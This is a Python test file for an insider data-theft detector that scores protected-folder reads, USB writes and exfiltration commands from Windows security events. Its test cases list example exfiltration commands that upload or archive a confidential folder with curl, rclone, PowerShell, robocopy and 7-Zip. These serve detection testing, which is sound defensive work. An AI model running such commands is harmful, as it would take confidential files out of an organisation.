"""Tests for the data-theft rules (no ES, no model). Plain runner: python this_file.py"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))
import live_rules as lr  # noqa: E402
from data_theft_signals import is_exfil_command, summarize_data_theft, watched_folders  # noqa: E402
from mitre_attack import tags_for_insider  # noqa: E402

W = ["d:\\sentinel_confidential"]
EVENING = lr.make_baseline([{"date": f"2026-12-{d:02d}", "hour": h, "priv_4672": 5, "ps_events": 5}
                            for d in range(1, 11) for h in (18, 19, 20, 21, 22)])
MODEL = {"risk_score": 5.0, "severity": "none", "alert": False, "reasons": []}


def f4663(name, mask="0x1", task="File System"):
    return {"winlog": {"event_id": "4663", "channel": "Security", "task": task,
                       "event_data": {"ObjectName": name, "AccessMask": mask, "SubjectUserName": "ali"}}}


def usb(name, mask="0x2"):
    return f4663("\\Device\\HarddiskVolume9\\" + name, mask, "Removable Storage")


def cmd(cl):
    return {"process": {"command_line": cl}, "winlog": {"event_id": "4688", "channel": "Security", "event_data": {}}}


def score(sig):
    return lr.score_live(MODEL, sig, "ali", 20, EVENING)


def test_counts_distinct_protected_files_only():
    evs = [f4663(f"D:\\Sentinel_Confidential\\hr\\f{i}.docx") for i in range(25)] * 4
    evs += [f4663("D:\\Sentinel_Confidential\\hr"), f4663("D:\\Sentinel_Confidential"), f4663("D:\\Sentinel_Confidential2\\x.txt"),
            f4663("D:\\Other\\a.txt"), f4663("D:\\Sentinel_Confidential\\attr.txt", "0x80"), f4663("D:\\Sentinel_Confidential\\desktop.ini")]
    assert summarize_data_theft(evs, W)["protected_files_read"] == 25


def test_usb_counts_writes_not_reads_or_windows_files():
    evs = [usb(f"f{i}.txt") for i in range(12)] + [usb("r.txt", "0x1"), usb("System Volume Information\\WPSettings.dat"), usb("")]
    assert summarize_data_theft(evs, W)["usb_files_written"] == 12


def test_usb_storage_connect_is_told_from_other_devices():
    dev = lambda i, c: {"winlog": {"event_id": "6416", "event_data": {"DeviceId": i, "ClassName": c}}}  # noqa: E731
    evs = [dev("USBSTOR\\Disk&Ven_SanDisk\\1", "DiskDrive"), dev("HID\\VID_046D\\7", "Mouse")]
    assert summarize_data_theft(evs, W)["usb_connected"] == 1


def test_exfil_commands():
    for c in (r"curl.exe -T D:\a.zip https://example.org/up", r'curl -F "file=@D:\a.zip" https://example.org', r"rclone copy D:\docs remote:x",
              r"powershell -c Invoke-WebRequest -Uri https://example.org -Method Post -InFile D:\a.zip",
              r"powershell -c Compress-Archive -Path D:\Sentinel_Confidential\* -DestinationPath C:\t\a.zip",
              r"robocopy D:/Sentinel_Confidential E:\x /E", r'"C:\Program Files\7-Zip\7z.exe" a x.7z D:\Sentinel_Confidential'):
        assert is_exfil_command(c, W), c
    for c in (r"curl -s http://127.0.0.1:8080/health", r"curl -fsSL -o a.zip https://example.org/a.zip", r"curl -t x https://example.org",
              r"robocopy D:\src E:\dst /E", r"powershell -c Compress-Archive D:\logs a.zip", r"dir D:\Sentinel_Confidential",
              r'findstr /s "curl -T a.zip" *.log', r'grep -rn "rclone copy x" docs', r"tar -xf a.tar"):
        assert not is_exfil_command(c, W), c


def test_text_in_a_here_document_is_not_a_command():
    # Found on real history (2026-12-23): our own script was written with a here-document that contained an example upload.
    up = "curl.exe -T D:\\a.zip https://example.org/up"
    wrap = "bash.exe -c \"python - <<'E'\nCONTROLS = ['" + up + "']\nE\n"
    assert not is_exfil_command(wrap + "echo done\"", W)
    assert not is_exfil_command("bash.exe -c \"cat > a.py <<\\'EOF\\'\n" + up, W)  # cut off before the end word
    assert is_exfil_command(wrap + up + "\"", W)  # a command after the here-document still counts
    assert is_exfil_command(up, W)  # and so does the upload process itself


def test_theft_alerts_in_a_usual_hour_and_two_signs_are_high():
    for sig in ({"protected_files_read": 20}, {"usb_files_written": 10}, {"exfil_commands": 1}):
        s = score(sig)
        assert s["alert"] and s["rule_hit"] and s["risk_score"] == 60.0, sig
        assert tags_for_insider(s["reasons"]), sig
    assert score({"protected_files_read": 25, "usb_files_written": 25})["severity"] == "high"


def test_small_normal_use_is_quiet():
    for sig in ({"protected_files_read": 19}, {"usb_files_written": 9, "usb_connected": 1}, {"usb_connected": 1}):
        assert not lr.score_live({**MODEL, "risk_score": 66.0}, sig, "ali", 20, EVENING)["alert"], sig


def test_config_is_readable():
    assert watched_folders() and all(f == f.lower() and not f.endswith("\\") for f in watched_folders())
    assert watched_folders(Path("missing.json")) == []


if __name__ == "__main__":
    for name, fn in list(globals().items()):
        if name.startswith("test_") and callable(fn):
            fn()
            print("PASS", name)
